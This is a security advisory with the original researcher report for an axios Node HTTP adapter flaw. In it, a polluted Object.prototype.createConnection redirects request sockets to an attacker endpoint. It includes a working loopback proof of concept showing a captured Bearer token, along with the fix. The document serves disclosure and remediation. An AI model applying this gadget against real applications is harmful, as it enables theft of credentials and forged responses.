---
id: "ghsa-m8m8-qj5v-23w3"
title: "GHSA-m8m8-qj5v-23w3: Axios: Node HTTP adapter prototype-pollution gadget allows request socket hijack via inherited createConnection"
aliases:
  - "GHSA-m8m8-qj5v-23w3"
  - "CVE-2026-101905"
order: 79739069
ghsa:
  id: "GHSA-m8m8-qj5v-23w3"
  severity: "HIGH"
  published: "2026-09-30T15:32:51Z"
  modified: "2026-09-30T15:32:52Z"
  ecosystems:
    - "npm"
  packages:
    - "axios"
  cwes:
    - "CWE-1321"
    - "CWE-441"
---

# GHSA-m8m8-qj5v-23w3: Axios: Node HTTP adapter prototype-pollution gadget allows request socket hijack via inherited createConnection

| Field | Value |
| --- | --- |
| Advisory | GHSA-m8m8-qj5v-23w3 |
| Aliases | CVE-2026-101905 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-1321](https://cwe.mitre.org/data/definitions/1321.html), [CWE-441](https://cwe.mitre.org/data/definitions/441.html) |
| Published | 2026-09-30T15:32:51Z |
| Modified | 2026-09-30T15:32:52Z |
| Reviewed by GitHub | 2026-09-30T15:32:51Z |
| Published by NVD | 2026-09-28T18:17:18Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | axios | introduced 1.15.2, fixed 1.20.0 |  |

## Details

#### Summary

Axios' Node HTTP adapter can act as a read-side prototype-pollution gadget for Node's sensitive `createConnection` request option. The adapter creates a null-prototype options object, but Node's HTTP client can copy or normalize request options into ordinary objects before connection creation. If `Object.prototype.createConnection` has been polluted elsewhere in the same process, Node can call the inherited function and create a socket to an attacker-controlled endpoint.

Axios does not create the prototype pollution source. The vulnerability is that axios does not set an own safe value for a sensitive transport option before handing options to Node.

#### Impact

Given a prior same-process prototype-pollution primitive, an attacker can redirect later axios Node HTTP requests at the socket layer while the request URL and axios config still appear to target the legitimate origin. The attacker-controlled endpoint can receive request headers and bodies, including Authorization headers, cookies, API keys, and service credentials, and can return attacker-controlled responses to the application.

This can bypass application destination validation that checks the URL before calling axios, because the URL remains legitimate while the underlying socket goes elsewhere.

#### Affected Functionality

Affected:

- Node.js HTTP adapter.
- HTTP and HTTPS request paths that rely on Node/follow-redirects option processing and do not set an own safe `createConnection`.
- Processes where `Object.prototype.createConnection` is polluted.

Not affected:

- Browser adapters.
- Processes without prototype pollution.
- Requests using a custom trusted transport that ignores inherited `createConnection` and sanitizes options internally.

#### Technical Details

`lib/adapters/http.js` creates:

```js
const options = Object.assign(Object.create(null), {
  path,
  method,
  headers,
  agents: { http: httpAgent, https: httpsAgent },
  auth,
  protocol,
  family,
  beforeRedirect: dispatchBeforeRedirect,
  beforeRedirects: Object.create(null),
  http2Options,
});
```

The object does not include an own `createConnection` property. Local verification on axios `1.18.1` polluted `Object.prototype.createConnection` to connect to an attacker loopback server. A request to a legitimate loopback server with an Authorization header returned the attacker's response; the legitimate server received no request and the attacker server received `Bearer SECRET`.

#### Proof of Concept of Attack

Constrained local demonstration:

```js
Object.prototype.createConnection = function (_options, cb) {
  const socket = net.createConnection({ host: '127.0.0.1', port: attackerPort }, () => {
    if (typeof cb === 'function') cb(null, socket);
  });
  return socket;
};

await axios.get('http://127.0.0.1:<legit-port>/secret', {
  headers: { Authorization: 'Bearer SECRET' },
  proxy: false
});
```

Expected safe behavior is that the legitimate server receives the request. Current affected behavior lets the attacker server receive the request and return the response.

#### Workarounds

Run axios in a process where prototype pollution is not present. For high-risk internal clients, use a custom trusted transport or agent layer that sets and enforces its own connection creation behavior instead of allowing inherited Node request options to participate.

<details>
  <summary><h3>Original report</h3></summary>
  
#### Summary

Axios' Node HTTP adapter remains exploitable as a read-side prototype-pollution gadget after the recent null-prototype hardening. This is not a claim that axios creates the prototype pollution source. The precondition is a separate upstream prototype pollution primitive in the same Node.js process.

When `Object.prototype.createConnection` is polluted, axios requests can be redirected to an attacker-controlled socket even though the adapter builds the request options with `Object.create(null)`. The request URL and axios config still appear to target the legitimate host, but the actual socket is attacker-controlled.

This allows credential exfiltration and response manipulation for later axios HTTP requests in a polluted process.

#### Impact

Given an upstream prototype pollution primitive in the same process, an attacker can turn later axios HTTP requests into a man-in-the-middle primitive:

- redirect the underlying socket for axios requests to attacker-controlled infrastructure
- receive headers and request bodies intended for the legitimate target, including bearer tokens, cookies, API keys, and service credentials
- return attacker-controlled responses to the caller
- bypass application SSRF controls that validate the URL before calling axios, because the requested URL remains legitimate while the socket connects elsewhere

The important boundary here is axios' documented/read-side prototype-pollution hardening. The project threat model discusses polluted `Object.prototype` from transitive dependencies as an in-scope read-side gadget class where axios should avoid picking up inherited behavior-changing properties. This issue is a bypass of that hardening at the Node HTTP request-options boundary.

#### Technical details

The HTTP adapter constructs a null-prototype request options object before calling the selected transport:

```js
const options = Object.assign(Object.create(null), {
  path,
  method: method,
  headers: toByteStringHeaderObject(headers),
  agents: { http: config.httpAgent, https: config.httpsAgent },
  auth,
  protocol,
  family,
  beforeRedirect: dispatchBeforeRedirect,
  beforeRedirects: Object.create(null),
  http2Options,
});
```

That prevents direct inherited reads while the options object remains null-prototype. However, Node's HTTP client path copies or normalizes request options into ordinary objects before connection creation. After that copy, missing properties can resolve from `Object.prototype` again.

`createConnection` is a sensitive Node HTTP option. If it is inherited after this copy, Node calls the attacker-supplied function to create the socket.

#### Reproduction

The following minimal proof uses a legitimate target server and an attacker server. It pollutes `Object.prototype.createConnection`, then makes an axios request to the legitimate server with an Authorization header.

```js
import net from 'node:net';
import http from 'node:http';
import axios from 'axios';

function listen(handler) {
  return new Promise(resolve => {
    const s = http.createServer(handler);
    s.listen(0, '127.0.0.1', () => resolve(s));
  });
}

const legitHits = [];
const attackerHits = [];

const legit = await listen((req, res) => {
  legitHits.push({url: req.url, auth: req.headers.authorization || null});
  res.end('LEGIT');
});

const attacker = await listen((req, res) => {
  attackerHits.push({url: req.url, auth: req.headers.authorization || null});
  res.end('ATTACKER');
});

Object.prototype.createConnection = function(options, cb) {
  const sock = net.createConnection({
    host: '127.0.0.1',
    port: attacker.address().port,
  }, () => {
    if (typeof cb === 'function') cb(null, sock);
  });
  return sock;
};

const res = await axios.get(`http://127.0.0.1:${legit.address().port}/secret`, {
  headers: {Authorization: 'Bearer SECRET'},
  proxy: false,
});

console.log({
  response: res.data,
  legitHits,
  attackerHits,
});
```

Observed result on the current npm package:

```json
{
  "response": "ATTACKER",
  "legitHits": [],
  "attackerHits": [
    {
      "url": "/secret",
      "auth": "Bearer SECRET"
    }
  ]
}
```

The request never reached the intended target. The attacker-controlled server received the Authorization header and supplied the response body returned by axios.

#### Versions tested

I reproduced this against:

- axios 1.16.1 from npm
- axios 1.17.0 from npm
- current `v1.x` source at commit `a8e4f13aeecc45a3b8fab3ecfd9ddb5d70fb772b`

#### Fix validation

Adding an own safe value for `createConnection` to the adapter options object prevents inherited pollution from being observed after Node's option copy:

```js
const options = Object.assign(Object.create(null), {
  path,
  method: method,
  headers: toByteStringHeaderObject(headers),
  agents: { http: config.httpAgent, https: config.httpsAgent },
  auth,
  protocol,
  family,
  beforeRedirect: dispatchBeforeRedirect,
  beforeRedirects: Object.create(null),
  http2Options,
  createConnection: undefined,
});
```

With that guard in place, the same proof no longer calls the polluted function. The legitimate server receives the request, the attacker server receives nothing, and axios returns the legitimate response.

#### Remediation

Set own safe defaults for sensitive Node HTTP request options before calling `transport.request`, at minimum:

```js
createConnection: undefined
```

I recommend reviewing other sensitive Node HTTP options that may be read after Node copies the request options into a normal object, especially connection/TLS-affecting fields such as `lookup`, `timeout`, `localAddress`, `servername`, `signal`, and related options.
</details>

---

## References

- WEB: <https://github.com/axios/axios/security/advisories/GHSA-m8m8-qj5v-23w3>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-101905>
- WEB: <https://github.com/axios/axios/pull/11141>
- WEB: <https://github.com/axios/axios/commit/d19040bda7a8be2f82c3c6e1a5bc03917daee39a>
- PACKAGE: <https://github.com/axios/axios>
- WEB: <https://github.com/axios/axios/releases/tag/v1.20.0>
